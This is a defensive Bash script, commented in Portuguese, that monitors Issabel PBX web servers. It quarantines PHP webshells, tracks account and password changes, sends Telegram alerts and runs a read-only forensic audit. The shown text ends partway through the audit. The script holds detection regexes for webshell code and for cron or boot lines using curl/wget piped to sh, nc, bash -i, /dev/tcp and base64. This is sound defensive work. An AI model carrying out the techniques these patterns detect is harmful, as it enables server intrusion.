#!/bin/bash
# ==============================================================================
# IPBX SENTINEL - Monitor de integridade web e anti-webshell (PRISMA TELECOM)
# ==============================================================================
# Compativel com Issabel 4 (CentOS 7) e Issabel 5 (Rocky Linux 8).
# Monitor UNICO de seguranca (substitui o antigo monitor_prisma.sh). A varredura de
# arquivos atua so na camada web (/var/www/html); nao toca nos scripts PHP legitimos
# do painel, APIs, WhatsApp ou webhooks. Os checks de host (firewall, dialplan, cron)
# apenas leem; o firewall so e reiniciado se SENTINEL_FIREWALL_HEAL=1. Nunca reinicia o Asterisk.
#
# O QUE FAZ
#  1. Webshells: procura assinaturas conhecidas (caso Emad e eval ofuscado em
#     cadeia, ex.: eval($a($b($c("...")))) ) em arquivos PHP.
#  2. Modulos falsos: diretorios de botnet em /admin/modules (phones, h, _cache,
#     tinfo, fpbxphones).
#  3. PHP em pastas estaticas (images/, img/): nunca deveria existir.
#  4. Contas e senhas: avisa se surgir usuario novo, senha alterada ou removido no
#     painel (acl.db), FreePBX (ampusers), MySQL e arquivos /etc/*.conf de credenciais.
#  5. Host (a cada minuto, leve): firewall parado ou sem regras (so alerta), dialplan malicioso
#     (thanku-outcall), crontab suspeito de asterisk/root e issabel-framework
#     vulneravel (aviso oficial 08/2026): so alertam.
#  6. Autoprotecao: watchdog restaura o proprio Sentinel/cron se forem apagados.
#  7. Para cada achado de arquivo: move para QUARENTENA (reversivel), avisa no Telegram com
#     data/hora, arquivo e IP de origem (quando aparece no log do Apache).
#
# USO
#   ipbx-sentinel --scan           varredura completa (padrao; roda na instalacao e sob demanda)
#   ipbx-sentinel --incremental    so arquivos alterados recentemente (cron)
#   ipbx-sentinel --update-framework  corrige issabel-framework vulneravel (snapshot + yum)
#   ipbx-sentinel --audit [DIAS] [full]   auditoria forense somente-leitura (contas, SSH, cron, processos, portas, rootkit, origem do ataque)
#   ipbx-sentinel --status         mostra se a vigilancia de contas consegue ler painel/MySQL/arquivos
#   ipbx-sentinel --host           so checks de host: firewall, dialplan, cron (cron, 1 min)
#   ipbx-sentinel --install        instala comando, config e cron (/etc/cron.d)
#   ipbx-sentinel --uninstall      remove o cron
#   ipbx-sentinel --list           lista itens em quarentena
#   ipbx-sentinel --restore ARQ    restaura um arquivo da quarentena
#   ipbx-sentinel --baseline       refaz a "foto" de contas/senhas (rode so com o servidor limpo)
#   ipbx-sentinel --test-alert     envia mensagem de teste ao Telegram
#   ipbx-sentinel --set-cliente "Nome" [host:porta]   define o cliente que aparece em TODOS os alertas
#   ipbx-sentinel --install [--cliente "Nome"]        o cliente nos alertas e o nome do host; --cliente e opcional (sobrescreve)
#   ipbx-sentinel --sudo-ok USUARIO   libera o aviso de sudo sem senha para um usuario legitimo (ex.: usuario padrao da nuvem)
#   ipbx-sentinel --selftest       testa o detector em pasta temporaria
#
# CONFIGURACAO (opcional) em /etc/ipbx/sentinel.conf (root, modo 600):
#   SENTINEL_ACTION=quarantine     # quarantine | alert (apenas avisa)
#   SENTINEL_HEAL_PERMS=0          # 1 = remove escrita de "outros" em arquivos web
#   SENTINEL_FIREWALL_HEAL=0       # 0 = so avisa (padrao; o firewall e gerido pela tela do Issabel) | 1 = tenta reiniciar o servico
#   SENTINEL_AUTO_UPDATE_FRAMEWORK=1  # 1 = ao instalar, atualiza issabel-framework vulneravel (snapshot antes)
# Cliente nos alertas: automatico (nome do host); para sobrescrever, /etc/ipbx/cliente.conf -> CLIENTE_NOME="..."  CLIENTE_ACESSO="host:porta" (opcional)
# Telegram: /etc/ipbx/telegram.conf  ->  TELEGRAM_BOT_TOKEN=...  TELEGRAM_CHAT_ID=...
# Excecoes (falsos positivos): /etc/ipbx/sentinel.allow (um caminho/glob por linha)
# ==============================================================================

# O cron roda com PATH curto (sem /sbin): sem isto "iptables" nao e achado e o firewall parecia vazio (falso alarme).
PATH="$PATH:/usr/local/sbin:/usr/local/bin:/usr/sbin:/sbin:/usr/bin:/bin"; export PATH
WEB_DIR="${WEB_DIR:-/var/www/html}"
CONF_FILE="${SENTINEL_CONF:-/etc/ipbx/sentinel.conf}"
TG_CONF="${SENTINEL_TG_CONF:-/etc/ipbx/telegram.conf}"
ALLOW_FILE="${SENTINEL_ALLOW:-/etc/ipbx/sentinel.allow}"
CLIENTE_CONF="${SENTINEL_CLIENTE_CONF:-/etc/ipbx/cliente.conf}"
QUAR_ROOT="${SENTINEL_QUAR:-/var/backup/ipbx/quarantine}"
LOG_FILE="${SENTINEL_LOG:-/var/log/ipbx-sentinel.log}"
LOCK_FILE="/var/run/ipbx-sentinel.lock"
INTERVAL_MIN=5
STATE_DIR="${SENTINEL_STATE:-/var/lib/ipbx-sentinel}"
ACL_DB="${SENTINEL_ACL_DB:-/var/www/db/acl.db}"
ISSABEL_CONF="${SENTINEL_ISSABEL_CONF:-/etc/issabel.conf}"
CRED_FILES="${SENTINEL_CRED_FILES:-/etc/issabel.conf /etc/amportal.conf /etc/freepbx.conf}"
HOSTNAME_S="$(hostname 2>/dev/null || echo pbx)"

SENTINEL_ACTION="${SENTINEL_ACTION:-quarantine}"
SENTINEL_HEAL_PERMS="${SENTINEL_HEAL_PERMS:-0}"
SENTINEL_FIREWALL_HEAL="${SENTINEL_FIREWALL_HEAL:-0}"
SENTINEL_SUDO_OK="${SENTINEL_SUDO_OK:-rocky}"                # usuarios com sudo sem senha liberados (rocky = usuario padrao da instalacao do Rocky Linux; outros: ipbx-sentinel --sudo-ok USUARIO)
[ -r "$CONF_FILE" ] && . "$CONF_FILE" 2>/dev/null
# Identificacao do cliente nos alertas (/etc/ipbx/cliente.conf: CLIENTE_NOME, CLIENTE_ACESSO opcional)
CLIENTE_NOME=""; CLIENTE_ACESSO=""
[ -r "$CLIENTE_CONF" ] && . "$CLIENTE_CONF" 2>/dev/null
[ -n "${SENTINEL_CLIENTE:-}" ] && CLIENTE_NOME="$SENTINEL_CLIENTE"
# Sem nome configurado: usa o nome do host (tira o prefixo/sufixo "ipbx" para ficar so o nome do cliente)
if [ -z "$CLIENTE_NOME" ]; then
  CLIENTE_NOME="$(printf '%s' "$HOSTNAME_S" | sed -E 's/^[Ii][Pp][Bb][Xx][-.]//; s/[.-][Ii][Pp][Bb][Xx]$//')"
  [ -n "$CLIENTE_NOME" ] || CLIENTE_NOME="$HOSTNAME_S"
fi
SEND_ALERTS="${SENTINEL_NO_ALERT:+0}"
SEND_ALERTS="${SEND_ALERTS:-1}"

# Modulos falsos conhecidos de botnet (nao existem no Issabel/FreePBX homologado)
ROGUE_MODULES=(phones h _cache tinfo fpbxphones)

# Assinaturas (grep -E). Alta confianca: Emad e eval encadeado de variaveis-funcao.
SIG_EMAD='Emad__Was__Here|EmadWasHere'
SIG_CHAIN='eval\(\s*\$[A-Za-z_][A-Za-z0-9_]*\(\s*\$[A-Za-z_][A-Za-z0-9_]*\('
SIG_DECODE='eval\(\s*(base64_decode|gzinflate|gzuncompress|str_rot13)\('
SIG_SUPER='(passthru|shell_exec|system|assert)\(\s*\$_(GET|POST|REQUEST|COOKIE)'
SIG_ALL="${SIG_EMAD}|${SIG_CHAIN}|${SIG_DECODE}|${SIG_SUPER}|c99shell|r57shell"

# Legitimos conhecidos (evita falso positivo): camada de compatibilidade PHP,
# XML_Unserializer (usa doubleval) e referencias somente-leitura do repositorio.
EXCLUDES=(
  -not -path "*/libraries/php-upgrade/*"
  -not -name "XML_Unserializer.php"
  -not -path "*/front_api/pabx_panel/Inspiracoes/*"
  -not -path "*/var/templates_c/*"
  -not -path "*/fop2/admin/kint.php"   # biblioteca de debug Kint do FOP2 (usa eval legitimo)
)

log() { echo "$(date '+%Y-%m-%d %H:%M:%S') $*" >> "$LOG_FILE" 2>/dev/null; [ -t 1 ] && echo "$*"; return 0; }

load_telegram() {
  TELEGRAM_BOT_TOKEN=""; TELEGRAM_CHAT_ID=""
  [ -r "$TG_CONF" ] && . "$TG_CONF" 2>/dev/null
  if [ -z "$TELEGRAM_BOT_TOKEN" ]; then
    # Compatibilidade: reaproveita as credenciais do monitor ja instalado na frota
    local m
    for m in /usr/local/bin/monitor_prisma.sh /usr/local/bin/monitor_issabel_users.sh /etc/ipbx/monitor_prisma.sh; do
      if [ -r "$m" ]; then
        TELEGRAM_BOT_TOKEN="$(sed -n 's/^TOKEN="\([^"]*\)".*/\1/p' "$m" | head -1)"
        TELEGRAM_CHAT_ID="$(sed -n 's/^CHAT_ID="\([^"]*\)".*/\1/p' "$m" | head -1)"
        [ -n "$TELEGRAM_BOT_TOKEN" ] && break
      fi
    done
  fi
}

# Padrao de notificacao: toda mensagem sai com cliente, servidor, IP e data.
# O chamador passa "TITULO" ou "TITULO\ndetalhes"; o cabecalho e montado aqui.
send_telegram() {
  if [ "${DIGEST_MODE:-0}" = "1" ]; then   # resumo diario: so junta os achados, nao envia na hora
    printf '%s\n' "$1" | awk 'NR==1{t=$0} NR>1&&NF&&$0!~/^Nada foi alterado/&&n<2{d[++n]=$0} END{printf "- %s", t; for(i=1;i<=n;i++) printf "\n    %s", substr(d[i],1,150); printf "\n"}' >> "$DIGEST_BUF"; return 0
  fi
  [ "$SEND_ALERTS" = "1" ] || return 0
  load_telegram
  [ -n "$TELEGRAM_BOT_TOKEN" ] && [ -n "$TELEGRAM_CHAT_ID" ] || { log "Telegram nao configurado; alerta nao enviado."; return 0; }
  local body="$1" icon="" nome="${CLIENTE_NOME:-}" ip title rest msg
  case "$body" in
    ALERTA*|FALHA*) icon="🚨 " ;;
    Firewall\ restabelecido*|*sucesso*) icon="✅ " ;;
    Teste*) icon="🔔 " ;;
  esac
  ip="$(hostname -I 2>/dev/null | awk '{print $1}')"
  title="${body%%$'\n'*}"; rest=""
  case "$body" in *$'\n'*) rest="${body#*$'\n'}" ;; esac
  msg="${icon}[${nome}] ${title}"$'\n'"🏢 Cliente: ${nome}"$'\n'"🖥 Servidor: ${HOSTNAME_S}${ip:+ ($ip)}"
  [ -n "$CLIENTE_ACESSO" ] && msg+=$'\n'"🔗 Acesso: ${CLIENTE_ACESSO}"
  msg+=$'\n'"🕒 $(date '+%d/%m/%Y %H:%M:%S')"
  [ -n "$rest" ] && msg+=$'\n\n'"${rest}"
  curl -s -m 15 -X POST "https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage" \
       --data-urlencode "chat_id=${TELEGRAM_CHAT_ID}" --data-urlencode "text=${msg}" >/dev/null 2>&1 || log "Falha ao enviar Telegram."
}

# Grava o nome do cliente (usado em todos os alertas). Sem aspas/cifrao/crase para nao quebrar o .conf.
set_conf() {  # $1 = CHAVE, $2 = VALOR (grava em /etc/ipbx/sentinel.conf, modo 600)
  mkdir -p "$(dirname "$CONF_FILE")" 2>/dev/null
  [ -f "$CONF_FILE" ] || { printf '# IPbx Sentinel\n' > "$CONF_FILE"; }
  grep -vE "^$1=" "$CONF_FILE" > "$CONF_FILE.tmp" 2>/dev/null; printf '%s=%s\n' "$1" "$2" >> "$CONF_FILE.tmp"
  mv -f "$CONF_FILE.tmp" "$CONF_FILE"; chmod 600 "$CONF_FILE" 2>/dev/null
}

set_cliente() {
  local nome acesso="${2:-}"
  nome="$(printf '%s' "$1" | tr -d '"`$\\\r\n' | sed 's/^ *//;s/ *$//' | cut -c1-60)"
  [ -n "$nome" ] || { echo "Informe o nome do cliente: ipbx-sentinel --set-cliente \"Nome do cliente\""; return 1; }
  acesso="$(printf '%s' "$acesso" | tr -d '"`$\\\r\n ' | cut -c1-120)"
  mkdir -p "$(dirname "$CLIENTE_CONF")"
  ( umask 077; printf '# Identificacao do cliente nos alertas do Telegram\nCLIENTE_NOME="%s"\nCLIENTE_ACESSO="%s"\n' "$nome" "$acesso" > "$CLIENTE_CONF" )
  chmod 600 "$CLIENTE_CONF" 2>/dev/null
  CLIENTE_NOME="$nome"; CLIENTE_ACESSO="$acesso"
  echo "Cliente definido: ${nome} ($CLIENTE_CONF)"
}

is_allowed() {  # $1 = caminho
  [ -r "$ALLOW_FILE" ] || return 1
  local pat
  while IFS= read -r pat; do
    case "$pat" in ''|\#*) continue ;; esac
    # shellcheck disable=SC2254
    case "$1" in $pat) return 0 ;; esac
  done < "$ALLOW_FILE"
  return 1
}

# IPs que acessaram a URL do arquivo (melhor esforco, logs do Apache)
source_ips() {
  local rel="${1#$WEB_DIR}" l out=""
  for l in ${SENTINEL_ACCESS_LOGS:-/var/log/httpd/access_log /var/log/httpd/ssl_access_log /var/log/apache2/access.log}; do
    [ -r "$l" ] || continue
    out="$out$(tail -n 100000 "$l" 2>/dev/null | grep -F -- "$rel" | awk '{print $1}')"$'\n'
  done
  echo "$out" | sed '/^$/d' | sort | uniq -c | sort -rn | head -3 | awk '{printf "%s(%sx) ", $2, $1}'
}

QUAR_DIR=""
FOUND=()   # linhas "motivo|caminho|destino|ips"

quarantine() {  # $1 = caminho, $2 = motivo
  local f="$1" why="$2" dest="" ips
  is_allowed "$f" && return 0
  [ -e "$f" ] || return 0
  ips="$(source_ips "$f")"
  if [ "$SENTINEL_ACTION" = "quarantine" ]; then
    [ -n "$QUAR_DIR" ] || { QUAR_DIR="$QUAR_ROOT/$(date '+%Y-%m-%d_%H%M%S')"; mkdir -p "$QUAR_DIR" && chmod 700 "$QUAR_ROOT" "$QUAR_DIR" 2>/dev/null; }
    dest="$QUAR_DIR/${f#/}"
    mkdir -p "$(dirname "$dest")" && mv -f "$f" "$dest" 2>/dev/null && { [ -d "$dest" ] || chmod 000 "$dest" 2>/dev/null; }
    printf '%s\t%s\t%s\t%s\n' "$(date '+%F %T')" "$f" "$dest" "$why" >> "$QUAR_ROOT/INDEX.tsv" 2>/dev/null
  fi
  FOUND+=("${why}|${f}|${dest}|${ips}")
  log "ACHADO [$why] $f -> ${dest:-(somente alerta)} ${ips:+IPs: $ips}"
}

scan_signatures() {  # $1 = "full" | "inc"
  local -a find_args=("$WEB_DIR" -type f \( -iname '*.php' -o -iname '*.phtml' -o -iname '*.phar' -o -iname '*.inc' -o -iname '*.php[3-8]' \))
  [ "$1" = "inc" ] && find_args+=(-mmin "-$((INTERVAL_MIN * 2))")
  find_args+=("${EXCLUDES[@]}" -print0)
  local f why
  while IFS= read -r -d '' f; do
    if grep -qE "$SIG_EMAD" "$f" 2>/dev/null; then why="assinatura Emad"
    elif grep -qE "$SIG_CHAIN" "$f" 2>/dev/null; then why="eval ofuscado em cadeia"
    elif grep -qE "$SIG_DECODE" "$f" 2>/dev/null; then why="eval de codigo decodificado"
    elif grep -qE "$SIG_SUPER" "$f" 2>/dev/null; then why="execucao de comando via requisicao"
    elif grep -qE 'c99shell|r57shell' "$f" 2>/dev/null; then why="webshell conhecida"
    else continue; fi
    quarantine "$f" "$why"
  done < <(find "${find_args[@]}" 2>/dev/null | xargs -0 -r grep -lZE "$SIG_ALL" 2>/dev/null)
}

scan_rogue_modules() {
  local m d
  for m in "${ROGUE_MODULES[@]}"; do
    d="$WEB_DIR/admin/modules/$m"
    [ -d "$d" ] && quarantine "$d" "modulo falso de botnet"
  done
}

scan_static_php() {
  local f
  while IFS= read -r -d '' f; do
    quarantine "$f" "PHP em pasta de imagens"
  done < <(find "$WEB_DIR" -type f \( -iname '*.php' -o -iname '*.phtml' -o -iname '*.phar' -o -iname '*.php[3-8]' \) \
            \( -path '*/images/*' -o -path '*/img/*' \) -not -path "*/front_api/pabx_panel/Inspiracoes/*" -print0 2>/dev/null)
}

heal_perms() {
  [ "$SENTINEL_HEAL_PERMS" = "1" ] || return 0
  # Conservador: apenas remove escrita de "outros" (nunca chmod/chown recursivo geral)
  local n
  n="$(find "$WEB_DIR" -type f -perm -0002 -not -path "*/var/templates_c/*" 2>/dev/null | wc -l)"
  [ "$n" -gt 0 ] && find "$WEB_DIR" -type f -perm -0002 -not -path "*/var/templates_c/*" -exec chmod o-w {} + 2>/dev/null
  log "Permissoes: escrita de 'outros' removida de $n arquivo(s)."
}


# ------------------------------------------------------------------------------
# VIGILANCIA DE CONTAS E SENHAS (caso Emad: invasor entrou como admin e alterou
# usuario do banco). Compara com uma "foto" da instalacao limpa. So ALERTA: nunca
# desfaz sozinho, pois uma troca de senha pode ser legitima. Hashes nao vao ao alerta.
# ------------------------------------------------------------------------------
IDENT_CHANGES=()

mysql_cmd() {  # $1 = SQL
  command -v mysql >/dev/null 2>&1 || return 1
  local pw=""
  [ -r "$ISSABEL_CONF" ] && pw="$(sed -n 's/^mysqlrootpwd=//p' "$ISSABEL_CONF" | head -1)"
  MYSQL_PWD="$pw" mysql -uroot -N -B -e "$1" 2>/dev/null
}

hash_line() { printf '%s' "$1" | sha256sum | awk '{print $1}'; }

identity_snapshot() {
  local out rc
  # Cada fonte so entra na comparacao se foi lida com sucesso (marca "ok|fonte"),
  # para uma leitura que falhou (ex.: banco fora do ar) nunca virar falso "removido".
  if command -v sqlite3 >/dev/null 2>&1 && [ -r "$ACL_DB" ]; then
    out="$(sqlite3 -separator '|' "$ACL_DB" "SELECT u.name, u.md5_password, IFNULL(group_concat(m.id_group),'') FROM acl_user u LEFT JOIN acl_membership m ON m.id_user=u.id GROUP BY u.id ORDER BY u.name;" 2>/dev/null)"; rc=$?
    if [ $rc -eq 0 ]; then echo "ok|painel|1"; echo "$out" | while IFS='|' read -r a b c; do [ -n "$a" ] && echo "painel|$a|$(hash_line "$b|$c")"; done; fi
  fi
  out="$(mysql_cmd "SELECT username, IFNULL(password_sha1,''), IFNULL(sections,'') FROM asterisk.ampusers ORDER BY username;")"; rc=$?
  if [ $rc -eq 0 ]; then echo "ok|freepbx|1"; echo "$out" | while IFS=$'\t' read -r a b c; do [ -n "$a" ] && echo "freepbx|$a|$(hash_line "$b|$c")"; done; fi
  out="$(mysql_cmd "SELECT CONCAT(User,'@',Host), IFNULL(Password,'') FROM mysql.user ORDER BY User,Host;")"; rc=$?
  [ $rc -ne 0 ] && { out="$(mysql_cmd "SELECT CONCAT(User,'@',Host), IFNULL(authentication_string,'') FROM mysql.user ORDER BY User,Host;")"; rc=$?; }
  if [ $rc -eq 0 ]; then echo "ok|mysql|1"; echo "$out" | while IFS=$'\t' read -r a b; do [ -n "$a" ] && echo "mysql|$a|$(hash_line "$b")"; done; fi
  local f
  for f in $CRED_FILES; do [ -r "$f" ] && echo "arquivo|$f|$(sha256sum "$f" | awk '{print $1}')"; done
  [ -n "$CRED_FILES" ] && echo "ok|arquivo|1"
  return 0
}

identity_check() {
  mkdir -p "$STATE_DIR" 2>/dev/null && chmod 700 "$STATE_DIR" 2>/dev/null
  local base="$STATE_DIR/identity.baseline" now="$STATE_DIR/identity.now"
  identity_snapshot | sort > "$now"
  # Fonte ilegivel = vigilancia cega naquela parte: avisa no log (uma vez por fonte)
  local fs
  for fs in painel freepbx mysql; do
    grep -qF "ok|$fs|" "$now" || { seen_once "cega|$fs" && log "AVISO: vigilancia de contas SEM leitura da fonte '$fs'. Diagnostico: ipbx-sentinel --status"; }
  done
  # Nomes suspeitos (caso real: usuario "atmin" no MySQL, sosia de "admin"). Independe da
  # foto: pega ate servidor ja invadido. Avisa uma unica vez por conta.
  local flagged="$STATE_DIR/identity.flagged" t0 k0 h0 n0
  while IFS='|' read -r t0 k0 h0; do
    [ "$t0" = "ok" ] && continue
    n0="${k0%%@*}"; n0="$(printf '%s' "$n0" | tr 'A-Z' 'a-z')"
    # root do MySQL liberado para qualquer origem (host %): acesso remoto total ao banco
    if [ "$t0" = "mysql" ] && [ "$n0" = "root" ]; then
      case "${k0#*@}" in *%*) grep -qxF "$t0|$k0" "$flagged" 2>/dev/null || { echo "$t0|$k0" >> "$flagged"; chmod 600 "$flagged" 2>/dev/null; IDENT_CHANGES+=("ROOT REMOTO ($t0): $k0 (root do MySQL aceita conexao de qualquer lugar)"); } ;; esac
    fi
    case "$n0" in
      emad|supportpbx|atmin|admln|adm1n|admim|admn|4dmin|hacker|backdoor|webadmin1|sqladmin)
        grep -qxF "$t0|$k0" "$flagged" 2>/dev/null || { echo "$t0|$k0" >> "$flagged"; chmod 600 "$flagged" 2>/dev/null; IDENT_CHANGES+=("NOME SUSPEITO ($t0): $k0 (parecido com admin / usado em invasoes)"); } ;;
    esac
  done < "$now"
  if [ ! -s "$base" ]; then
    [ -s "$now" ] || { seen_once "identidade-cega" && log "AVISO: vigilancia de contas INATIVA (nenhuma fonte legivel). Diagnostico: ipbx-sentinel --status"; }
    if [ -s "$now" ]; then cp -f "$now" "$base"; chmod 600 "$base" "$now"; log "Foto inicial de contas/senhas criada ($(wc -l < "$base") itens). Garanta que o servidor estava limpo neste momento."; fi
    return 0
  fi
  if [ ! -s "$now" ]; then   # sem leitura (ex.: banco fora do ar): nao conclui nada, mas avisa (uma vez)
    seen_once "identidade-cega" && log "AVISO: vigilancia de contas INATIVA (nenhuma fonte legivel). Diagnostico: ipbx-sentinel --status"
    return 0
  fi
  # Fonte lida pela 1a vez (ex.: MySQL ficou acessivel agora): entra na foto sem alarme
  local src
  for src in painel freepbx mysql arquivo; do
    if grep -qF "ok|$src|" "$now" && ! grep -qF "ok|$src|" "$base"; then
      grep -E "^(ok\|)?$src\|" "$now" >> "$base"; sort -u -o "$base" "$base"; log "Fonte '$src' adicionada a foto de contas."
    fi
  done
  local k t
  # novos ou alterados
  while IFS='|' read -r t k h; do
    [ "$t" = "ok" ] && continue
    local old; old="$(grep -F "$t|$k|" "$base" | head -1 | cut -d'|' -f3)"
    if [ -z "$old" ]; then grep -qF "ok|$t|" "$base" && IDENT_CHANGES+=("NOVO ($t): $k")
    elif [ "$old" != "$h" ]; then IDENT_CHANGES+=("ALTERADO ($t): $k (senha/permissoes mudaram)"); fi
  done < "$now"
  # removidos
  while IFS='|' read -r t k h; do
    [ "$t" = "ok" ] && continue
    grep -qF "ok|$t|" "$now" || continue            # fonte nao lida agora: nao conclui
    grep -qF "$t|$k|" "$now" || IDENT_CHANGES+=("REMOVIDO ($t): $k")
  done < "$base"
  if [ "${#IDENT_CHANGES[@]}" -gt 0 ]; then
    cp -f "$base" "$base.prev" 2>/dev/null
    { cat "$now"; while IFS='|' read -r t k h; do [ "$t" = "ok" ] || grep -qF "ok|$t|" "$now" || echo "$t|$k|$h"; done < "$base"; grep -F 'ok|' "$base" | while read -r l; do grep -qF "$l" "$now" || echo "$l"; done; } | sort -u > "$base.new" && mv -f "$base.new" "$base"
    chmod 600 "$base" "$base.prev" "$now" 2>/dev/null   # alerta uma vez; nova foto passa a valer (fontes nao lidas ficam como estavam)
  fi
}

# Diagnostico: quais fontes de contas/senhas o Sentinel consegue ler neste servidor
identity_status() {
  local pw="" n
  echo "Vigilancia de contas e senhas - fontes:"
  if ! command -v sqlite3 >/dev/null 2>&1; then echo "  [X] painel (acl.db): comando sqlite3 nao instalado (yum install -y sqlite)"
  elif [ ! -r "$ACL_DB" ]; then echo "  [X] painel (acl.db): arquivo $ACL_DB nao encontrado/legivel"
  else n="$(sqlite3 "$ACL_DB" 'SELECT count(*) FROM acl_user;' 2>/dev/null)" && echo "  [OK] painel (acl.db): ${n} usuario(s)" || echo "  [X] painel (acl.db): consulta falhou"; fi
  if ! command -v mysql >/dev/null 2>&1; then echo "  [X] MySQL/FreePBX: comando mysql nao instalado"
  else
    [ -r "$ISSABEL_CONF" ] && pw="$(sed -n 's/^mysqlrootpwd=//p' "$ISSABEL_CONF" | head -1)"
    if n="$(MYSQL_PWD="$pw" mysql -uroot -N -B -e 'SELECT count(*) FROM mysql.user;' 2>/dev/null)"; then echo "  [OK] MySQL: ${n} usuario(s) (root acessivel)"
    else echo "  [X] MySQL: nao foi possivel entrar como root (senha em $ISSABEL_CONF ausente ou diferente?)"; fi
  fi
  local f; for f in $CRED_FILES; do [ -r "$f" ] && echo "  [OK] arquivo $f" || echo "  [--] arquivo $f (nao existe)"; done
}

# ------------------------------------------------------------------------------
# AUDITORIA FORENSE (somente leitura): o que um invasor costuma deixar para tras alem
# dos arquivos web. Nao altera nada. Relatorio tambem em /var/log/ipbx-sentinel-audit-*.txt
# ------------------------------------------------------------------------------
cmd_audit() {
  local days="${1:-30}" mode="${2:-quick}" AF=0 out ts; ts="$(date '+%Y%m%d_%H%M%S')"
  out="${SENTINEL_AUDIT_OUT:-/var/log/ipbx-sentinel-audit-${ts}.txt}"
  { 
  sec()  { echo; echo "== $* =="; }
  warn() { echo "  [!] $*"; AF=$((AF+1)); }
  info() { echo "  $*"; }
  echo "AUDITORIA IPbx Sentinel - ${HOSTNAME_S} - $(date '+%d/%m/%Y %H:%M:%S') (arquivos alterados nos ultimos ${days} dias)"

  sec "1. Contas do sistema e acesso SSH"
  awk -F: '$3==0 && $1!="root"{print $1}' /etc/passwd 2>/dev/null | while read -r u; do warn "usuario com UID 0 alem do root: $u"; done
  awk -F: '$3>=1000 && $7 !~ /(nologin|false)$/ {print "  usuario com shell de login: "$1" (uid "$3")"}' /etc/passwd 2>/dev/null
  local d f
  for d in /root $(awk -F: '$7 !~ /(nologin|false|sync|shutdown|halt)$/ && $6 ~ /^\// {print $6}' /etc/passwd 2>/dev/null | sort -u); do
    f="$d/.ssh/authorized_keys"; [ -s "$f" ] || continue
    info "chaves SSH em $f:"; command -v ssh-keygen >/dev/null 2>&1 && ssh-keygen -lf "$f" 2>/dev/null | sed 's/^/     /'
    warn "confira se TODAS as chaves acima sao suas ($f)"
  done
  grep -rhE 'NOPASSWD' /etc/sudoers /etc/sudoers.d 2>/dev/null | grep -v '^\s*#' | while read -r l; do
    if echo "$l" | grep -qE 'NOPASSWD:\s*ALL\s*$'; then
      # root e os usuarios liberados (SENTINEL_SUDO_OK, ex.: rocky = usuario padrao da nuvem) nao sao risco: so informa
      case ",root,${SENTINEL_SUDO_OK// /}," in
        *",$(echo "$l" | awk '{print $1}'),"*) info "sudo sem senha (usuario liberado): $l" ;;
        *) warn "sudo SEM SENHA PARA QUALQUER COMANDO (nao e padrao do Issabel): $l" ;;
      esac
    else info "sudo (comando especifico): $l"; fi
  done
  grep -hiE '^\s*(PermitRootLogin|PasswordAuthentication|Port)\s' /etc/ssh/sshd_config 2>/dev/null | sed 's/^/  sshd: /'

  sec "2. Agendamentos (cron)"
  local u pat='curl|wget|base64|/tmp/|/dev/shm|/var/tmp|nc -|bash -i|python -c|perl -e|\.sh *>|supportpbx|emad|postroot'
  for u in $(cut -d: -f1 /etc/passwd 2>/dev/null); do
    crontab -l -u "$u" 2>/dev/null | grep -v '^#' | grep -E "$pat" | while read -r l; do warn "cron de $u: $l"; done
  done
  # um aviso por arquivo (com a 1a linha e a contagem); ignora o que e do proprio Sentinel/painel e o atualizador GeoIP do firewall
  grep -rcE "$pat" /etc/cron.d /etc/cron.hourly /etc/cron.daily /etc/cron.weekly /etc/crontab 2>/dev/null | grep -vE ':0$|ipbx-sentinel|ipbx-watchdog|ipbx-front-api|ipbx-autoupdate|geoip_update' | while IFS=: read -r f n; do
    warn "$f ($n linha(s) suspeita(s)); 1a: $(grep -E "$pat" "$f" | grep -v '^\s*#' | head -1 | cut -c1-110)"
  done
  info "arquivos em /etc/cron.d: $(ls /etc/cron.d 2>/dev/null | tr '\n' ' ')"

  sec "3. Processos suspeitos"
  local pid exe
  for pid in $(ls /proc 2>/dev/null | grep -E '^[0-9]+$'); do
    exe="$(readlink "/proc/$pid/exe" 2>/dev/null)" || continue
    case "$exe" in
      /tmp/*|/var/tmp/*|/dev/shm/*|*"(deleted)"*) warn "processo $pid rodando de local suspeito: $exe ($(tr '\0' ' ' < /proc/$pid/cmdline 2>/dev/null | cut -c1-80))" ;;
    esac
  done
  pgrep -af 'sipsentinel/agent\.py|svmap|svwar|svcrack|sipvicious' 2>/dev/null | grep -v 'pgrep' | head -5 | while read -r l; do warn "PROCESSO DE ATAQUE SIP em execucao (botnet): $(echo "$l" | cut -c1-120)"; done
  info "maiores consumidores de CPU:"; ps -eo pid,user,pcpu,comm --sort=-pcpu 2>/dev/null | head -6 | sed 's/^/     /'

  sec "4. Portas abertas"
  ss -tlnpH 2>/dev/null | awk '{print "  TCP "$4"  "$6}' | head -30
  ss -tlnH 2>/dev/null | awk '{print $4}' | grep -E '^(\*|0\.0\.0\.0|\[::\]):(3306|5038|5432|6379|27017|11211|9200)$' | while read -r l; do warn "porta sensivel aberta para todas as interfaces: $l"; done

  sec "5. Persistencia e rootkit"
  for f in /opt/sipsentinel /etc/sipsentinel /tmp/.sipvicious-home; do [ -e "$f" ] && warn "pasta de ferramenta de ataque SIP (botnet): $f"; done
  [ -s /etc/ld.so.preload ] && warn "/etc/ld.so.preload existe (tipico de rootkit): $(cat /etc/ld.so.preload | head -3 | tr '\n' ' ')"
  for f in /etc/rc.local /etc/rc.d/rc.local; do
    [ -r "$f" ] || continue
    grep -vE '^\s*(#|$)' "$f" 2>/dev/null | while read -r l; do
      if echo "$l" | grep -qE '(curl|wget)[^|]*\|[^|]*(ba)?sh|postroot|nc -|/dev/tcp|base64'; then warn "$f BAIXA/EXECUTA SCRIPT REMOTO NO BOOT: $l"; else info "$f: $l"; fi
    done
  done
  for f in /etc/passwd /etc/shadow /etc/group /etc/gshadow /etc/sudoers /etc/rc.local /etc/rc.d/rc.local /etc/crontab /var/spool/cron/root /var/spool/cron/asterisk; do
    [ -e "$f" ] && lsattr -d "$f" 2>/dev/null | awk '{print $1}' | grep -qE 'i|a' && warn "atributo imutavel/append-only em $f (invasor impede remocao): chattr -i -a $f"
  done
  find /etc/systemd/system /usr/lib/systemd/system -type f -name '*.service' -mtime "-${days}" 2>/dev/null | head -10 | while read -r l; do
    if own="$(rpm -qf "$l" 2>/dev/null | head -1)" && [ -n "$own" ] && ! echo "$own" | grep -qiE 'not owned|nenhum pacote'; then own="pacote: $own"; else own="NENHUM PACOTE: nao veio de instalacao oficial"; fi
    warn "servico systemd criado/alterado recentemente: $l  ($own)"
